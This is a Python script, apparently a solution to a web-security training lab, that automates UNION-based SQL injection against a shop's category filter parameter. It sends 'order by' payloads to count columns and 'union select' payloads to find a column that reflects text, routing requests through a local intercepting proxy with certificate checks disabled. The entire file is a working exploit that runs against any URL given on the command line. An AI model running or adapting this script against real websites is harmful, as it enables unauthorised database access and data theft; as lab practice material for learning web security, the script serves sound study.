import requests
import sys
import urllib3
import urllib
from bs4 import BeautifulSoup
import re
urllib3.disable_warnings(urllib3.exceptions.InsecureRequestWarning)

proxies={'http':'http://127.0.0.1:8080','https':'http://127.0.0.1:8080'}

def sqli_num_columns(s,url):
	path="/filter?category=Accessories"
	for i in range(1,10):
		payload=f"' order by {i}-- -"
		payload_enc=urllib.parse.quote(payload)
		print(payload_enc)
		r=s.get(url+path+payload_enc,verify=False,proxies=proxies)
		if "500" in str(r.status_code):
			print(f"[+] Congratulations Sqli payload was successful and the number of columns is {i-1}")
			return i-1
		else:
			print(f"[+] {i} is the current value of columns")

def sqli_find_text_column(s,url,num_col):
	path="/filter?category=Pets"
	for i in range(1,num_col+1):
		string="'RUGWTP'"
		list=["NULL"]*num_col
		list[i-1]=string
		payload=f"' union select "+','.join(list)+"-- -"
		payload_enc=urllib.parse.quote(payload)
		print(payload)
		r=s.get(url+path+payload_enc,verify=False,proxies=proxies)
		res=r.text
		soup = BeautifulSoup(res, 'html.parser')
		code=string.strip('\'')
		if soup.body:
			result = soup.body.find(string=code)
			if result:
				print(f"[+] Congratulations! SQLi payload was successful.")
				print(f"[+] The column containing text is: {i}")
				break
			else:
				print(f"[-] Text '{code}' not found in body for column {i}")
		else:
			print(f"[!] Warning: Response for column {i} had no <body> tag. (Status: {r.status_code})")

if __name__ == "__main__":
	if len(sys.argv) != 2:
		print(f"[-] Usage python3 {sys.argv} https://vlunerablewebsite.com")
		sys.exit(-1)
	url=sys.argv[1].rstrip("/")
	s=requests.Session()
	num_col=sqli_num_columns(s,url)
	sqli_find_text_column(s,url,num_col)
